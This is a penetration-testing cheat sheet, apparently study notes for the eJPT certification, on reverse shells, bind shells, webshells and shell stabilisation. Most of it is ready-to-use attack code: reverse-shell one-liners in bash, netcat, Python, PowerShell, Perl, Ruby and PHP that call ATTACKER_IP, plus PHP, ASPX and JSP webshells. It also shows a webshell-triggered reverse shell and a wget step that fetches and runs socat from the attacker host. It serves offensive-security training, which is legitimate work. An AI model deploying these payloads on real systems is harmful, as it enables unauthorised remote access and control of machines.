# Shells - Reverse Shells, Bind Shells, Webshells

## Concepts

### Reverse Shell vs Bind Shell

|Type|Who connects|When to use|
|---|---|---|
|**Reverse shell**|Target connects back to you|Most common — works through NAT and most firewalls|
|**Bind shell**|You connect to the target|Use when the target can't initiate outbound connections|

### Staged vs Stageless

|Type|How it works|Catch with|
|---|---|---|
|**Stageless**|Full payload in one file — connects and gives shell immediately|`nc -lvnp <port>` or `multi/handler`|
|**Staged**|Small stager connects first, downloads full payload from your listener|`multi/handler` only — netcat won't work|

See [[11-CHEATSHEETS/msfvenom]] for generating payloads with msfvenom.

---

## Setting Up a Listener

Always start your listener **before** triggering the payload.

```bash
# Netcat — works for stageless shells
nc -lvnp 4444

# Metasploit multi/handler — required for staged payloads and Meterpreter
msfconsole -q
use exploit/multi/handler
set PAYLOAD <match your payload exactly>
set LHOST <your IP>
set LPORT 4444
run -j        # -j = background job, keeps console free
```

> Ports below 1024 require `sudo`. Use 4444, 9001, 1234 etc. to avoid this. If a port is blocked, try 80, 443, or 8080 — often allowed through firewalls.

---

## Reverse Shell One-Liners

Replace `ATTACKER_IP` and `PORT` throughout. Try multiple if the first fails — tool availability varies by system.

### Bash

```bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Alternative (useful if above is blocked)
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'

# Via /dev/tcp — requires bash compiled with --enable-net-redirections
# Not available on minimal installs (Alpine, busybox)
```

### Netcat

```bash
# With -e flag (traditional netcat / ncat)
nc -e /bin/bash ATTACKER_IP 4444
nc -e /bin/sh ATTACKER_IP 4444

# Without -e flag (OpenBSD netcat — most modern Linux distros)
# Uses a named pipe (FIFO) to create circular data flow
mkfifo /tmp/f; nc ATTACKER_IP 4444 < /tmp/f | /bin/sh > /tmp/f 2>&1; rm /tmp/f

# Bind shell (no -e flag) — listens on target, you connect to it
mkfifo /tmp/f; nc -lvnp 8080 < /tmp/f | /bin/sh > /tmp/f 2>&1; rm /tmp/f
# Then from attacker: nc <target_ip> 8080
```

> Most modern Linux distros ship OpenBSD netcat which removes `-e` for security reasons. The named pipe method recreates the same functionality. Both commands clean up `/tmp/f` when the connection closes.

### Python

```bash
# Python 3
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATTACKER_IP",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'

# Python 2
python -c 'import socket,os,pty;s=socket.socket();s.connect(("ATTACKER_IP",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'

# Check which is available
which python3 python 2>/dev/null
```

### PowerShell (Windows)

```powershell
# Full interactive PowerShell reverse shell
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# Shorter — basic cmd shell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('ATTACKER_IP',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write([Text.Encoding]::ASCII.GetBytes($r),0,$r.Length)}"
```

### Perl

```bash
perl -e 'use Socket;$i="ATTACKER_IP";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
```

### Ruby

```bash
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("ATTACKER_IP","4444");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

### PHP (command line)

```bash
php -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

### Choosing the Right One

|Situation|Use|
|---|---|
|Linux, bash available|`bash -i >& /dev/tcp/...`|
|Linux, no -e netcat|mkfifo + netcat|
|Python on target|Python one-liner — spawns PTY, more stable|
|Windows target|PowerShell|
|Scripting language injection (web app)|Python or Perl — no binary needed|
|Full Meterpreter session wanted|msfvenom payload + multi/handler|

---

## Webshells

A webshell is a server-side script that accepts commands via HTTP and executes them on the server. Useful when firewalls block reverse shells but allow HTTP/HTTPS traffic.

**Workflow:** upload script → trigger via URL → execute commands → upgrade to full reverse shell

### Pre-built Webshells on Kali (check the)

```bash
ls /usr/share/webshells/
ls /usr/share/webshells/php/

# PentestMonkey PHP reverse shell — edit LHOST and LPORT, then upload
cp /usr/share/webshells/php/php-reverse-shell.php .
nano php-reverse-shell.php    # change $ip and $port at the top
```

### PHP Webshell (minimal)

```php
<?php echo shell_exec($_GET["cmd"]); ?>
```

```bash
# Usage
curl "http://<target>/uploads/shell.php?cmd=id"
curl "http://<target>/uploads/shell.php?cmd=whoami"
```

### PHP Webshell (with output formatting)

```php
<?php echo "<pre>" . shell_exec($_GET["cmd"]) . "</pre>"; ?>
```

### PHP Webshell (POST-based — avoids GET logging)

```php
<?php
if ($_POST['cmd']) {
    echo "<pre>" . shell_exec($_POST['cmd']) . "</pre>";
}
?>
```

```bash
curl -X POST -d "cmd=id" http://<target>/uploads/shell.php
```

### PHP Webshell with Password Protection

```php
<?php
$password = "yourpassword";
if ($_POST['auth'] === $password && $_POST['cmd']) {
    echo "<pre>" . shell_exec($_POST['cmd']) . "</pre>";
}
?>
```

### ASPX Webshell (Windows IIS / .NET)

```aspx
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
if (Request["cmd"] != null) {
    Process p = new Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + Request["cmd"];
    p.StartInfo.UseShellExecute = false;
    p.StartInfo.RedirectStandardOutput = true;
    p.Start();
    Response.Write("<pre>" + p.StandardOutput.ReadToEnd() + "</pre>");
}
%>
```

### JSP Webshell (Tomcat / Java servers)

```jsp
<%@ page import="java.io.*" %>
<%
String cmd = request.getParameter("cmd");
if (cmd != null) {
    Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", cmd});
    BufferedReader reader = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line;
    out.println("<pre>");
    while ((line = reader.readLine()) != null) { out.println(line); }
    out.println("</pre>");
}
%>
```


### Upgrading a Webshell to a Full Reverse Shell

Webshells are limited — one command at a time, no interactivity. Upgrade to a proper shell as soon as possible.

```bash
# Start listener first
nc -lvnp 4444

# Then trigger via webshell URL — Linux target:
curl "http://<target>/shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/ATTACKER_IP/4444+0>%261'"

# Or use curl which handles encoding:
curl "http://<target>/shell.php?cmd=bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'"

# Windows target — trigger PowerShell reverse shell via webshell:
# URL-encode the PowerShell one-liner and pass as cmd parameter
# Easiest: use Burp to send the request with the raw PowerShell in the body
```

---

## Shell Stabilisation

Raw shells are fragile — Ctrl+C kills them, no tab complete, no arrow keys. Stabilise immediately.

### Method 1 — Python PTY (most common)

```bash
# On target
python3 -c 'import pty; pty.spawn("/bin/bash")'
# or: python -c 'import pty; pty.spawn("/bin/bash")'

# Background it
Ctrl+Z

# Fix your terminal
stty raw -echo; fg

# Set terminal type and size (run 'stty size' locally to get your dimensions)
export TERM=xterm
stty rows 38 columns 116
```

### Method 2 — script

```bash
script /dev/null -c bash
# Then: Ctrl+Z → stty raw -echo; fg → export TERM=xterm
```

### Method 3 — socat (fully stable, best option)

```bash
# Attacker — start listener
socat file:`tty`,raw,echo=0 tcp-listen:4444

# Target — connect back (needs socat installed or transferred)
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4444
```

Transfer socat if not on target:

```bash
# Attacker — serve it
python3 -m http.server 80

# Target — download and run
wget http://ATTACKER_IP/socat -O /tmp/socat; chmod +x /tmp/socat
/tmp/socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4444
```

### Method 4 — rlwrap (Windows shells)

Windows shells don't have Python PTY. Use `rlwrap` on your listener for arrow keys and history:

```bash
# Attacker — wrap netcat with rlwrap
rlwrap nc -lvnp 4444
```

### Upgrade Shell → Meterpreter

If you have a basic shell and want full Meterpreter capabilities:

```bash
# In msfconsole
use post/multi/manage/shell_to_meterpreter
set SESSION <id>
run
```

---

## Payload Selection Strategy

|Factor|Consideration|
|---|---|
|**Target OS**|Windows → PowerShell. Linux → bash, Python, netcat|
|**Available tools**|Check with `which python3 nc perl ruby php`|
|**Network restrictions**|Try ports 80, 443, 8080 if 4444 is blocked|
|**Execution context**|Web shell → use webshell payloads. SSH/RCE → direct one-liners|
|**Need Meterpreter**|Generate with msfvenom, catch with multi/handler|

---

## eJPT Tips

- **Try bash first** — it's on almost every Linux system and the one-liner is simple.
- **If bash fails, try Python** — the Python payload spawns a PTY directly so it's more stable than raw bash.
- **OpenBSD netcat doesn't have `-e`** — use the mkfifo method instead. `nc --help` will tell you which variant is installed.
- **Port 4444 is obvious** — if nothing connects, try 80 or 443. Web traffic is almost never blocked outbound.
- **Stabilise before doing anything else** — a raw shell that dies when you press Ctrl+C is a liability. 30 seconds to stabilise saves hours of reconnecting.
- **Webshells → full shells immediately** — webshells are one-command-at-a-time and fragile. Use them to trigger a reverse shell, then work in the proper shell.
- **`/usr/share/webshells/`** — check here before writing your own. PentestMonkey's PHP reverse shell is the standard, just edit the IP and port.
- **URL-encode when passing payloads through webshells** — spaces, `&`, `>`, `|` all break HTTP parameters. Use Burp or curl which handles encoding, rather than pasting raw into a browser URL.
- **Keep a listener open** — start `nc -lvnp 4444` or `multi/handler` before triggering anything. If you trigger first, the connection drops before anything is listening.
- **PayloadsAllTheThings** — bookmark `https://github.com/swisskyrepo/PayloadsAllTheThings` for unusual platforms (Android, Java, Groovy, Lua, etc.)